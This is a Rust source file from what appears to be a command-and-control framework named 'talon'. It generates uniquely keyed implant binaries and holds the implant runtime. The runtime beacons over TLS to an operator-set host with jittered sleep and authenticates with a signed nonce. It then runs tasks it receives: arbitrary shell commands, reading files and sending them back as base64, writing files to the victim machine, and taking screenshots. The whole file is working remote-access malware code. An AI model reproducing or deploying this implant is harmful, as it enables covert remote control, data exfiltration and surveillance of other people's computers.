//! Implant generation and the implant runtime the generated binary executes.
//!
//! `generate_implant` compiles a real binary against the talon library, with
//! fresh keys and the transport identity embedded, so every build has unique
//! bytes. `run_embedded_implant` is the entry point that binary calls.

use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime};

use rand::Rng;
use rustls::ServerName;
use serde_json::Value;
use tokio_rustls::TlsConnector;

use super::certs::{sha256_hex, ServerIdentity};
use super::config::ImplantConfig;
use super::error::C2Error;
use super::keys::{generate_implant_key, public_from_private, random_hex_id, sign_nonce};
use super::profile::C2Profile;
use super::protocol::{read_msg, write_msg, WireMsg};
use super::session::Evidence;
use super::tls::client_config;
use super::transport::Transport;

/// A built implant: the compiled binary plus the identity it was built with.
#[derive(Debug)]
pub struct Implant {
    pub path: PathBuf,
    pub bytes: Vec<u8>,
    pub sha256: String,
    pub fingerprint: String,
    pub public_key_der: Vec<u8>,
    pub build_id: String,
    pub profile: C2Profile,
    pub server_identity: ServerIdentity,
}

const WRAPPER_SOURCE: &str = "fn main() {\n    let cfg = include_bytes!(\"implant.cfg\");\n    std::process::exit(talon::c2_tools::run_embedded_implant(cfg));\n}\n";

/// Build an implant for `profile` using fresh keys and the given server identity.
pub fn generate_implant(profile: &C2Profile) -> Result<Implant, C2Error> {
    let identity = ServerIdentity::generate(profile.transport)?;
    build_implant(profile, &identity)
}

pub(crate) fn build_implant(
    profile: &C2Profile,
    identity: &ServerIdentity,
) -> Result<Implant, C2Error> {
    let platform = normalize_platform(&profile.platform);
    let arch = normalize_arch(&profile.arch);
    let (host_os, host_arch) = host_target();
    if platform != host_os || arch != host_arch {
        return Err(C2Error::NotImplemented {
            feature: format!("implant for {platform}/{arch}"),
            missing: format!(
                "a cross-compiler (this build only produces {host_os}/{host_arch} binaries)"
            ),
        });
    }

    let key = generate_implant_key()?;
    let build_id = random_hex_id(16);
    let config = ImplantConfig {
        transport: profile.transport.as_str().to_string(),
        platform,
        arch,
        host: profile.host.clone(),
        port: profile.port,
        private_key_hex: key.private_key_hex,
        server_cert_b64: match profile.transport {
            Transport::Https => Some(base64::encode(&identity.server_cert_der)),
            _ => None,
        },
        ca_cert_b64: identity.ca_cert_der.as_ref().map(|d| base64::encode(d)),
        client_cert_b64: identity.client_cert_der.as_ref().map(|d| base64::encode(d)),
        client_key_b64: identity.client_key_der.as_ref().map(|d| base64::encode(d)),
        kill_date: profile.kill_date.clone(),
        sleep_min_ms: profile.sleep_min_ms,
        sleep_max_ms: profile.sleep_max_ms,
        encoder: profile.encoder.clone(),
        obfuscate: profile.obfuscate.clone(),
        http: profile.http.clone(),
        build_id: build_id.clone(),
    };
    let config_json = serde_json::to_vec(&config)?;
    let dir = tempfile::tempdir().map_err(|e| C2Error::Build(e.to_string()))?;
    let main_path = dir.path().join("main.rs");
    let cfg_path = dir.path().join("implant.cfg");
    std::fs::write(&cfg_path, &config_json).map_err(|e| C2Error::Build(e.to_string()))?;
    std::fs::write(&main_path, WRAPPER_SOURCE).map_err(|e| C2Error::Build(e.to_string()))?;
    let out_path = std::env::temp_dir().join(format!(
        "talon_implant_{}{}",
        build_id,
        std::env::consts::EXE_SUFFIX
    ));
    let bin_name = format!("talon_implant_{build_id}");
    compile_wrapper(&main_path, &out_path, &bin_name)?;
    let bytes = std::fs::read(&out_path).map_err(|e| C2Error::Build(e.to_string()))?;
    let sha256 = sha256_hex(&bytes);
    Ok(Implant {
        path: out_path,
        bytes,
        sha256,
        fingerprint: key.fingerprint,
        public_key_der: key.public_key_der,
        build_id,
        profile: profile.clone(),
        server_identity: identity.clone(),
    })
}

fn compile_wrapper(main_path: &Path, out_path: &Path, bin_name: &str) -> Result<(), C2Error> {
    // Build through cargo so dependency build scripts run and their
    // `cargo:rustc-link-search` directives are honoured. A direct
    // `rustc --extern talon=<rlib>` bypasses those directives, so the
    // `windows` crate's raw-dylib import library is never found and the link
    // dies with LNK1181. The unique bin name keeps parallel builds from
    // overwriting each other's output in the shared target directory.
    let dir = main_path
        .parent()
        .ok_or_else(|| C2Error::Build("implant temp dir has no parent".to_string()))?;

    let repo = env!("CARGO_MANIFEST_DIR").replace('\\', "/");
    let manifest = format!(
        "[package]\nname = \"{bin_name}\"\nversion = \"0.0.0\"\nedition = \"2021\"\n\n[[bin]]\nname = \"{bin_name}\"\npath = \"main.rs\"\n\n[dependencies]\ntalon = {{ path = \"{repo}\" }}\n"
    );
    std::fs::write(dir.join("Cargo.toml"), manifest).map_err(|e| C2Error::Build(e.to_string()))?;

    let cargo = std::env::var("CARGO").unwrap_or_else(|_| "cargo".to_string());
    let output = std::process::Command::new(&cargo)
        .current_dir(dir)
        .env(
            "CARGO_TARGET_DIR",
            format!("{}/target", env!("CARGO_MANIFEST_DIR")),
        )
        .args(["build", "--offline", "--quiet"])
        .output()
        .map_err(|e| C2Error::Build(format!("could not run {cargo}: {e}")))?;
    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        return Err(C2Error::Build(format!(
            "cargo build failed: {}",
            stderr.trim()
        )));
    }

    let exe = format!("{bin_name}{}", std::env::consts::EXE_SUFFIX);
    let built = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("target")
        .join("debug")
        .join(&exe);
    std::fs::copy(&built, out_path).map_err(|e| C2Error::Build(e.to_string()))?;
    Ok(())
}

fn find_talon_rlib() -> Result<(PathBuf, PathBuf), C2Error> {
    let mut candidates: Vec<PathBuf> = Vec::new();
    if let Ok(exe) = std::env::current_exe() {
        if let Some(dir) = exe.parent() {
            candidates.push(dir.to_path_buf());
        }
    }
    let manifest = env!("CARGO_MANIFEST_DIR");
    for profile in ["debug", "release"] {
        candidates.push(
            Path::new(manifest)
                .join("target")
                .join(profile)
                .join("deps"),
        );
    }
    for dir in candidates {
        if let Some(rlib) = find_newest(&dir, "libtalon-", ".rlib") {
            return Ok((rlib, dir));
        }
    }
    Err(C2Error::Build(
        "no libtalon rlib found; run `cargo build` first so the implant can link the talon library"
            .to_string(),
    ))
}

fn find_newest(dir: &Path, prefix: &str, suffix: &str) -> Option<PathBuf> {
    let mut best: Option<(SystemTime, PathBuf)> = None;
    let entries = std::fs::read_dir(dir).ok()?;
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if name.starts_with(prefix) && name.ends_with(suffix) {
            let modified = entry
                .metadata()
                .ok()?
                .modified()
                .unwrap_or(SystemTime::UNIX_EPOCH);
            if best.as_ref().map(|(t, _)| *t < modified).unwrap_or(true) {
                best = Some((modified, entry.path()));
            }
        }
    }
    best.map(|(_, p)| p)
}

fn host_target() -> (&'static str, &'static str) {
    let os = match std::env::consts::OS {
        "windows" => "windows",
        "linux" => "linux",
        "macos" => "macos",
        other => other,
    };
    let arch = match std::env::consts::ARCH {
        "x86_64" => "x86_64",
        "x86" => "x86",
        "aarch64" => "aarch64",
        other => other,
    };
    (os, arch)
}

fn normalize_platform(platform: &str) -> String {
    match platform.trim().to_ascii_lowercase().as_str() {
        "osx" | "mac" | "darwin" => "macos".to_string(),
        other => other.to_string(),
    }
}

fn normalize_arch(arch: &str) -> String {
    match arch.trim().to_ascii_lowercase().as_str() {
        "amd64" | "x64" => "x86_64".to_string(),
        "arm64" => "aarch64".to_string(),
        "i386" | "i686" => "x86".to_string(),
        other => other.to_string(),
    }
}

/// Entry point invoked by a generated implant binary. Returns a process exit code.
pub fn run_embedded_implant(config: &[u8]) -> i32 {
    match run_implant(config) {
        Ok(()) => 0,
        Err(e) => {
            eprintln!("talon implant: {e}");
            1
        }
    }
}

fn run_implant(config: &[u8]) -> Result<(), C2Error> {
    let cfg: ImplantConfig =
        serde_json::from_slice(config).map_err(|e| C2Error::Config(e.to_string()))?;
    let rt = tokio::runtime::Runtime::new().map_err(|e| C2Error::Io(e.to_string()))?;
    rt.block_on(implant_main(cfg))
}

async fn implant_main(cfg: ImplantConfig) -> Result<(), C2Error> {
    let tls_config = client_config(&cfg)?;
    let connector = TlsConnector::from(tls_config);
    let addr = format!("{}:{}", cfg.host, cfg.port);
    let tcp = tokio::net::TcpStream::connect(&addr)
        .await
        .map_err(|e| C2Error::Io(format!("connecting to {addr}: {e}")))?;
    let server_name =
        ServerName::try_from(cfg.host.as_str()).map_err(|e| C2Error::Tls(e.to_string()))?;
    let mut stream = connector
        .connect(server_name, tcp)
        .await
        .map_err(|e| C2Error::Tls(e.to_string()))?;

    let (_, fingerprint) = public_from_private(&cfg.private_key_hex)?;
    write_msg(
        &mut stream,
        &WireMsg::Hello {
            fingerprint,
            build_id: cfg.build_id.clone(),
        },
    )
    .await?;

    let nonce_hex = match read_msg(&mut stream).await? {
        WireMsg::Challenge { nonce } => nonce,
        WireMsg::Denied { reason } => return Err(C2Error::Scope(reason)),
        _ => return Err(C2Error::Protocol("expected challenge".to_string())),
    };
    let nonce_bytes = hex::decode(&nonce_hex).map_err(|e| C2Error::Protocol(e.to_string()))?;
    if nonce_bytes.len() != 32 {
        return Err(C2Error::Protocol(
            "challenge nonce must be 32 bytes".to_string(),
        ));
    }
    let mut nonce = [0u8; 32];
    nonce.copy_from_slice(&nonce_bytes);
    let signature = sign_nonce(&cfg.private_key_hex, &nonce)?;
    write_msg(
        &mut stream,
        &WireMsg::Auth {
            nonce: nonce_hex,
            signature,
        },
    )
    .await?;

    match read_msg(&mut stream).await? {
        WireMsg::AuthOk { .. } => {}
        WireMsg::Denied { reason } => return Err(C2Error::Scope(reason)),
        _ => return Err(C2Error::Protocol("expected auth result".to_string())),
    }

    loop {
        write_msg(&mut stream, &WireMsg::TaskPoll).await?;
        match read_msg(&mut stream).await? {
            WireMsg::NoTask => sleep_jitter(cfg.sleep_min_ms, cfg.sleep_max_ms).await,
            WireMsg::Task { id, op, args } => {
                let evidence = execute(&op, &args);
                write_msg(&mut stream, &WireMsg::TaskResult { id, evidence }).await?;
            }
            WireMsg::Shutdown => return Ok(()),
            WireMsg::Denied { reason } => return Err(C2Error::Protocol(reason)),
            _ => return Err(C2Error::Protocol("unexpected message".to_string())),
        }
    }
}

async fn sleep_jitter(min_ms: u64, max_ms: u64) {
    let (lo, hi) = if min_ms <= max_ms {
        (min_ms, max_ms)
    } else {
        (max_ms, min_ms)
    };
    let ms = if hi <= lo {
        lo
    } else {
        rand::thread_rng().gen_range(lo..=hi)
    };
    tokio::time::sleep(Duration::from_millis(ms)).await;
}

fn execute(op: &str, args: &Value) -> Evidence {
    match op {
        "shell" => run_shell(args.get("cmd").and_then(|v| v.as_str()).unwrap_or("")),
        "upload" => do_upload(args),
        "download" => do_download(args),
        "screenshot" => do_screenshot(),
        other => Evidence {
            stderr: format!("unknown op {other}"),
            exit: -1,
            ..Evidence::default()
        },
    }
}

fn run_shell(cmd: &str) -> Evidence {
    #[cfg(windows)]
    let output = std::process::Command::new("cmd").args(["/C", cmd]).output();
    #[cfg(not(windows))]
    let output = std::process::Command::new("sh").args(["-c", cmd]).output();

    match output {
        Ok(o) => Evidence {
            stdout: String::from_utf8_lossy(&o.stdout).into_owned(),
            stderr: String::from_utf8_lossy(&o.stderr).into_owned(),
            exit: o.status.code().unwrap_or(-1),
            evidence: std::collections::HashMap::new(),
        },
        Err(e) => Evidence {
            stderr: e.to_string(),
            exit: -1,
            ..Evidence::default()
        },
    }
}

fn do_upload(args: &Value) -> Evidence {
    let remote = args
        .get("remote_path")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let b64 = args
        .get("data_base64")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let data = match base64::decode(b64) {
        Ok(d) => d,
        Err(e) => {
            return Evidence {
                stderr: format!("bad upload payload: {e}"),
                exit: -1,
                ..Evidence::default()
            }
        }
    };
    match std::fs::write(remote, &data) {
        Ok(()) => {
            let mut evidence = std::collections::HashMap::new();
            evidence.insert("path".to_string(), remote.to_string());
            evidence.insert("bytes_written".to_string(), data.len().to_string());
            evidence.insert("sha256".to_string(), sha256_hex(&data));
            Evidence {
                stdout: "uploaded".to_string(),
                exit: 0,
                evidence,
                ..Evidence::default()
            }
        }
        Err(e) => Evidence {
            stderr: e.to_string(),
            exit: -1,
            ..Evidence::default()
        },
    }
}

fn do_download(args: &Value) -> Evidence {
    let remote = args
        .get("remote_path")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    match std::fs::read(remote) {
        Ok(data) => {
            let mut evidence = std::collections::HashMap::new();
            evidence.insert("path".to_string(), remote.to_string());
            evidence.insert("bytes".to_string(), data.len().to_string());
            evidence.insert("sha256".to_string(), sha256_hex(&data));
            evidence.insert("data_base64".to_string(), base64::encode(&data));
            Evidence {
                stdout: "downloaded".to_string(),
                exit: 0,
                evidence,
                ..Evidence::default()
            }
        }
        Err(e) => Evidence {
            stderr: e.to_string(),
            exit: -1,
            ..Evidence::default()
        },
    }
}

fn do_screenshot() -> Evidence {
    match capture_screen_png() {
        Ok(png) => {
            let mut evidence = std::collections::HashMap::new();
            evidence.insert("kind".to_string(), "screenshot".to_string());
            evidence.insert("format".to_string(), "png".to_string());
            evidence.insert("bytes".to_string(), png.len().to_string());
            evidence.insert("data_base64".to_string(), base64::encode(&png));
            Evidence {
                stdout: "screenshot captured".to_string(),
                exit: 0,
                evidence,
                ..Evidence::default()
            }
        }
        Err(e) => Evidence {
            stderr: e,
            exit: -1,
            ..Evidence::default()
        },
    }
}

/// Run a screen-capture helper with a hard timeout. A session without an
/// interactive desktop can hang on `CopyFromScreen` (Windows) or `import`
/// (X11); this guarantees the call returns a named error instead of blocking
/// the implant forever.
fn run_capture_tool(cmd: &str, args: &[&str]) -> Result<(), String> {
    let mut child = std::process::Command::new(cmd)
        .args(args)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .map_err(|e| e.to_string())?;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(15);
    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                if !status.success() {
                    return Err(format!("{cmd} exited {status}"));
                }
                return Ok(());
            }
            Ok(None) => {
                if std::time::Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(format!("{cmd} timed out after 15s"));
                }
                std::thread::sleep(std::time::Duration::from_millis(100));
            }
            Err(e) => return Err(format!("{cmd} wait failed: {e}")),
        }
    }
}

fn capture_screen_png() -> Result<Vec<u8>, String> {
    #[cfg(windows)]
    {
        let script = "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; \
                      $b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; \
                      $bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height; \
                      $g=[System.Drawing.Graphics]::FromImage($bmp); \
                      $g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size); \
                      $bmp.Save($env:TEMP+'\\talon_shot.png',[System.Drawing.Imaging.ImageFormat]::Png)";
        let path = std::env::temp_dir().join("talon_shot.png");
        let _ = std::fs::remove_file(&path);
        run_capture_tool(
            "powershell",
            &["-NoProfile", "-NonInteractive", "-Command", script],
        )
        .map_err(|e| format!("screenshot requires an interactive desktop session: {e}"))?;
        std::fs::read(&path).map_err(|e| format!("screenshot read failed: {e}"))
    }
    #[cfg(not(windows))]
    {
        let mut last = String::new();
        for (tool, args) in [
            ("import", &["-window", "root", "/tmp/talon_shot.png"][..]),
            ("scrot", &["/tmp/talon_shot.png"][..]),
        ] {
            match run_capture_tool(tool, args) {
                Ok(()) => {
                    if let Ok(data) = std::fs::read("/tmp/talon_shot.png") {
                        return Ok(data);
                    }
                }
                Err(e) => last = e,
            }
        }
        Err(format!(
            "screenshot requires an available capture tool (import/scrot); none succeeded ({last})"
        ))
    }
}
